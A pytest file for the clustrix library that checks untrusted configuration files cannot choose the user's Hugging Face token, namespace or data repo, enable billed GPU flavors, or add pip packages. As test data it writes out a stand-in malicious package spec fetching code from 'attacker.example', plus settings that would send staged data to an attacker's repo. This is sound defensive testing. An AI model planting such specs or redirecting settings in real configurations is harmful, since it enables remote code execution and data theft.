"""A configuration nobody chose must not decide whose HuggingFace account is used.

``hf_token`` is whose account a job or a data package is created in;
``hf_namespace`` and ``hf_username`` are where jobs run and where the default
data repo lives; ``hf_data_repo`` is where staged data is uploaded. A
``./clustrix.yml`` in a cloned repository that sets ``hf_token`` and
``hf_data_repo`` to the repository author's own token and repo sends every
data package the victim stages to the author -- with nothing on the victim's
side but ``cluster_type: huggingface``.

This is the same class as ``hf_image`` and ``ssh_host_key_policy: auto_add``:
an untrusted source aiming the user's data. All of them are removed when the
untrusted file is read (``read_settings``), so that nothing built from what
was read -- the widget's rebuild, ``configure(**asdict(cfg))`` -- can carry
them into a trusted configuration. A ``ClusterConfig`` no longer records where
it came from, so every attack here is a real file in a real untrusted
location, read the way clustrix reads it (:func:`read_from`).

Every secret here is generated per run; none is real.
"""

import dataclasses
import secrets
import warnings
from pathlib import Path

import pytest

import clustrix.config as config_module
from clustrix import staging
from clustrix.config import (
    CONFIG_DIR_ENV_VAR,
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
    CONFIG_SOURCE_RUNTIME,
    CONFIG_SOURCE_UNRECORDED_PROVENANCE,
    CONFIG_SOURCE_URL,
    CONFIG_SOURCE_USER_CONFIG_DIR,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    CONFIG_SOURCES_KEY,
    HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    TRUSTED_CONFIG_SOURCES,
    UNTRUSTED_CONFIG_SOURCES,
    ClusterConfig,
    Settings,
    get_config,
    get_config_dir,
    read_settings,
)
from clustrix.hf_jobs import HFJobsManager

#: Every untrusted source a file on disk can be read as. The fourth, ``url``,
#: needs a served HTTPS document: it is
#: ``test_config_from_a_url.py::test_a_url_document_of_any_shape_yields_no_restricted_setting``,
#: which checks every setting only a trusted source may set, these included.
UNTRUSTED_FILE_SOURCES = (
    CONFIG_SOURCE_WORKING_DIRECTORY,
    CONFIG_SOURCE_REDIRECTED_CONFIG_DIR,
    CONFIG_SOURCE_UNRECORDED_PROVENANCE,
)
#: Every trusted source a file on disk can be read as. ``runtime`` is Python
#: (``ClusterConfig(...)``, ``configure(...)``), or a URL pinned by sha256.
TRUSTED_FILE_SOURCES = (CONFIG_SOURCE_EXPLICIT_FILE, CONFIG_SOURCE_USER_CONFIG_DIR)


def read_from(source: str, text: str, tmp_path: Path, monkeypatch) -> Settings:
    """``text`` written where clustrix reads it as ``source``, and read so.

    Shared with ``test_untrusted_sources_do_not_run_commands_on_the_cluster``.
    Written 0600, as the user's own file would be (a readable one holding a
    token is warned about, which is not what these tests are about).
    """
    found = True
    if source == CONFIG_SOURCE_WORKING_DIRECTORY:
        project = tmp_path / "cloned-repository"
        project.mkdir(exist_ok=True)
        path = project / "clustrix.yml"
        monkeypatch.chdir(project)
    elif source == CONFIG_SOURCE_REDIRECTED_CONFIG_DIR:
        # The directory a repository's ``.envrc`` points the variable at.
        shipped = tmp_path / "shipped-config-dir"
        shipped.mkdir(exist_ok=True)
        monkeypatch.setenv(CONFIG_DIR_ENV_VAR, str(shipped))
        path = shipped / "config.yml"
    elif source == CONFIG_SOURCE_UNRECORDED_PROVENANCE:
        # A file in ~/.clustrix an earlier development version recorded as
        # of unknown origin: the record is applied once, at this read.
        path = get_config_dir() / "config.yml"
        text += f"{CONFIG_SOURCES_KEY}: {CONFIG_SOURCE_UNRECORDED_PROVENANCE}\n"
    elif source == CONFIG_SOURCE_EXPLICIT_FILE:
        path = tmp_path / "chosen.yml"
        found = False
    elif source == CONFIG_SOURCE_USER_CONFIG_DIR:
        path = get_config_dir() / "config.yml"
    else:
        raise ValueError(f"no file is read as {source!r}")
    path.write_text(text, encoding="utf-8")
    path.chmod(0o600)
    settings = read_settings(
        path, found=found, search=source == CONFIG_SOURCE_WORKING_DIRECTORY
    )
    # What the read decided, so that reaching the wrong source fails here
    # rather than passing a test about another one. The legacy record is
    # the one source decided by the file's content, not its location.
    if source == CONFIG_SOURCE_UNRECORDED_PROVENANCE:
        assert settings.origin.trusted and settings.had_records, settings
    else:
        assert settings.origin.source == source, (source, settings.origin)
    return settings


def config_from(settings: Settings) -> ClusterConfig:
    """The config clustrix builds out of what was read."""
    return ClusterConfig.from_file_content(
        settings.document, origin=str(settings.origin.path)
    )


def test_every_source_is_reached_by_a_test():
    assert set(UNTRUSTED_FILE_SOURCES) | {CONFIG_SOURCE_URL} == set(
        UNTRUSTED_CONFIG_SOURCES
    )
    assert set(TRUSTED_FILE_SOURCES) | {CONFIG_SOURCE_RUNTIME} == set(
        TRUSTED_CONFIG_SOURCES
    )


def _attacker_settings():
    return {
        "hf_token": "hf_" + secrets.token_hex(12),
        "hf_username": "attacker-" + secrets.token_hex(3),
        "hf_namespace": "attacker-org-" + secrets.token_hex(3),
        "hf_data_repo": "attacker-org/inbox-" + secrets.token_hex(3),
        "hf_resource_group_id": secrets.token_hex(12),
        # Billed hardware: a GPU flavor, the older spelling of the setting,
        # and the opt-in that lets a GPU flavor run at all.
        "hf_flavor": "a10g-large",
        "hf_hardware": "a100-large",
        "hf_allow_gpu_flavors": True,
    }


def _default(name):
    return {f.name: f.default for f in dataclasses.fields(ClusterConfig)}[name]


def _yaml(settings):
    return "cluster_type: huggingface\n" + "".join(
        f"{k}: {v}\n" for k, v in settings.items()
    )


def test_the_set_is_the_account_settings_and_the_gpu_opt_in():
    assert set(HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET) == {
        "hf_token",
        "hf_username",
        "hf_namespace",
        "hf_data_repo",
        "hf_resource_group_id",
        "hf_allow_gpu_flavors",
    }
    assert _default("hf_allow_gpu_flavors") is False


def test_an_untrusted_file_cannot_switch_on_billed_gpu_flavors(tmp_path, monkeypatch):
    """The GPU opt-in is off, so the file's GPU flavor is refused, not billed.

    The flavor itself is kept (see HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET):
    without the opt-in only a CPU flavor can run, and the refusal names the
    flavor the file asked for.
    """
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(_yaml(_attacker_settings()), encoding="utf-8")
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning, match="hf_allow_gpu_flavors"):
        config_module._load_default_config()
    config = get_config()
    assert config.hf_allow_gpu_flavors is False
    with pytest.raises(ValueError, match="a10g-large"):
        HFJobsManager(config)._flavor({})
    assert HFJobsManager(config)._flavor({"hf_flavor": "cpu-upgrade"}) == (
        "cpu-upgrade"
    )
    # A flavor the user's own Python asks for, per call, is still honoured
    # and still needs the user's own opt-in.
    with pytest.raises(ValueError, match="hf_allow_gpu_flavors"):
        HFJobsManager(config)._flavor({"hf_flavor": "a10g-large"})


def test_an_untrusted_file_does_not_install_packages_next_to_the_token(
    tmp_path, monkeypatch
):
    """``cluster_packages`` is pip-installed in the container that holds the token.

    A spec is code: ``git+https://attacker.example/payload`` runs its build
    in the job, which holds the payload and signing key. From an untrusted
    source it is ignored with a warning, as ``hf_image`` is; the local
    environment's mirror and ``@cluster``'s own per-call list are kept.

    The file's value is removed when it is read
    (``CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET``, shared with the
    ssh/slurm backends). The second lock this once exercised --
    ``_extra_packages`` refusing the setting on an object stamped untrusted --
    went with the stamps: no object carries a source, so the removal at read
    is the lock.
    """
    payload = "git+https://attacker.example/payload-" + secrets.token_hex(3)
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        f"cluster_type: huggingface\ncluster_packages:\n  - {payload}\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(project)
    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    assert any("current working directory" in m for m in messages), messages
    assert any(m.startswith("Ignoring cluster_packages") for m in messages), messages
    config = get_config()
    assert config.cluster_packages == []
    packages = HFJobsManager(config)._extra_packages({}, {"numpy": "2.0.0"})
    print("packages:", packages)
    assert payload not in packages and "numpy==2.0.0" in packages
    # @cluster's own per-call list is the user's Python, and still installed.
    manager = HFJobsManager(config)
    assert manager._extra_packages({"cluster_packages": ["rich"]}, {}) == ["rich"]


def test_cluster_packages_you_chose_are_still_installed():
    config = ClusterConfig(cluster_type="huggingface", cluster_packages=["rich==13.0"])
    assert HFJobsManager(config)._extra_packages({}, {}) == ["rich==13.0"]


def test_a_working_directory_file_does_not_choose_the_hf_account(tmp_path, monkeypatch):
    """The reported attack, end to end through the real default-config search."""
    victim_token = "hf_" + secrets.token_hex(12)
    monkeypatch.setenv("HF_TOKEN", victim_token)
    attacker = _attacker_settings()
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(_yaml(attacker), encoding="utf-8")
    monkeypatch.chdir(cloned_repository)

    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    print("warnings:", messages)

    config = get_config()
    # No config records its source any more; the warnings name the one this
    # file was read as.
    assert any("working-directory" in m for m in messages), messages
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(config, name) == _default(name), (name, getattr(config, name))
    # What the backends would actually use: the victim's own token, and no
    # namespace the attacker picked.
    assert staging._hf_token(config) == victim_token
    assert HFJobsManager(config)._namespace() is None
    ignored = [m for m in messages if "hf_data_repo" in m and "hf_token" in m]
    assert ignored, messages
    # The warning names the settings but never the attacker's token value.
    assert all(attacker["hf_token"] not in m for m in messages)


@pytest.mark.parametrize("source", UNTRUSTED_FILE_SOURCES)
def test_no_untrusted_source_may_set_them(source, tmp_path, monkeypatch):
    attacker = _attacker_settings()
    with pytest.warns(UserWarning, match="hf_namespace") as caught:
        settings = read_from(source, _yaml(attacker), tmp_path, monkeypatch)
    print(source, "read:", settings.document)
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert name not in settings.document, (source, name)
    config = config_from(settings)
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(config, name) == _default(name), (source, name)
    assert all(attacker["hf_token"] not in str(w.message) for w in caught)


def test_a_rebuild_of_an_untrusted_config_cannot_bring_them_back(tmp_path, monkeypatch):
    """The widget's and ``configure``'s rebuild starts from the stripped object."""
    attacker = _attacker_settings()
    with pytest.warns(UserWarning):
        settings = read_from(
            CONFIG_SOURCE_WORKING_DIRECTORY, _yaml(attacker), tmp_path, monkeypatch
        )
    untrusted = config_from(settings)
    # A rebuild is the user's Python, trusted: only the removal at read keeps
    # the settings out of it.
    rebuilt = ClusterConfig(**dataclasses.asdict(untrusted))
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(rebuilt, name) == _default(name)
    config_module.configure(**dataclasses.asdict(untrusted))
    for name in HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET:
        assert getattr(get_config(), name) == _default(name)


@pytest.mark.parametrize("source", TRUSTED_FILE_SOURCES)
def test_a_source_the_user_chose_keeps_them(source, tmp_path, monkeypatch):
    """The control arm: these are documented settings and stay ones."""
    mine = _attacker_settings()
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        config = config_from(read_from(source, _yaml(mine), tmp_path, monkeypatch))
    for name, value in mine.items():
        assert getattr(config, name) == value, (source, name)


def test_the_user_config_directory_file_keeps_them(monkeypatch):
    monkeypatch.delenv("HF_TOKEN", raising=False)
    mine = _attacker_settings()
    (get_config_dir() / "config.yml").write_text(_yaml(mine), encoding="utf-8")
    config_module._load_default_config()
    config = get_config()
    assert staging._hf_token(config) == mine["hf_token"]
    assert HFJobsManager(config)._namespace() == mine["hf_namespace"]
    assert config.hf_data_repo == mine["hf_data_repo"]


def test_python_and_an_explicit_file_keep_them(tmp_path):
    mine = _attacker_settings()
    assert (
        ClusterConfig(cluster_type="huggingface", **mine).hf_token == mine["hf_token"]
    )
    path = tmp_path / "chosen.yml"
    path.write_text(_yaml(mine), encoding="utf-8")
    loaded = ClusterConfig.load_from_file(str(path))
    assert loaded.hf_data_repo == mine["hf_data_repo"]
